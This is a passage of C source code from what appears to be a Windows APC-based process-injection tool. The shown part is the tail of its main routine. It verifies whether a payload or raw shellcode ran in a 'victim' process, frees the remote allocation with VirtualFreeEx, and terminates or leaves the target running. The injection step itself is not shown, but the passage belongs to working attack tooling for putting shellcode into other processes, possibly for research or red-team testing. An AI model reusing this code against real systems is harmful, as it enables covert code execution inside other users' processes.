                                outbuf, sizeof(outbuf), &outlen)) {
                fwrite(outbuf, 1, outlen, stdout);
                fflush(stdout);
                printf("[+] verified print_message output: MutaGen-ICE\n");
            } else {
                fwrite(outbuf, 1, outlen, stdout);
                fflush(stdout);
                fprintf(stderr, "[-] print_message output 'MutaGen-ICE' not observed on victim "
                                "stdout within %lu ms\n", (unsigned long)timeout_ms);
                goto cleanup;
            }
        } else if (!result_check && !spawned) {
            printf("[*] raw shellcode delivery is not remotely verifiable on an existing "
                   "--pid target\n");
        }
    }

    rc = 0;

cleanup:
    /* Only release the remote buffer once queued APCs cannot still reference it.
     * A pending APC left in another thread would otherwise jump into freed
     * memory and destabilize the target. */
    if (h_proc && remote_buf && !process_exited) {
        if (safe_to_free) {
            if (VirtualFreeEx(h_proc, remote_buf, 0, MEM_RELEASE)) {
                printf("[+] VirtualFreeEx: 0x%p\n", remote_buf);
            } else {
                fprintf(stderr, "[-] VirtualFreeEx failed (error %lu)\n", GetLastError());
            }
        } else if (!spawned || keep_victim) {
            printf("[*] leaving remote allocation 0x%p in target (queued APC may still be pending)\n",
                   remote_buf);
        }
    }
    free_thread_set(&threads);
    if (h_proc) CloseHandle(h_proc);
    if (h_victim_out) CloseHandle(h_victim_out);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        printf("[*] cleanup: handles closed; existing target left running, APC returned "
               "to ntdll dispatcher\n");
    }

    if (sc_owned) {
        free((void *)sc);
    }

    return rc;
}
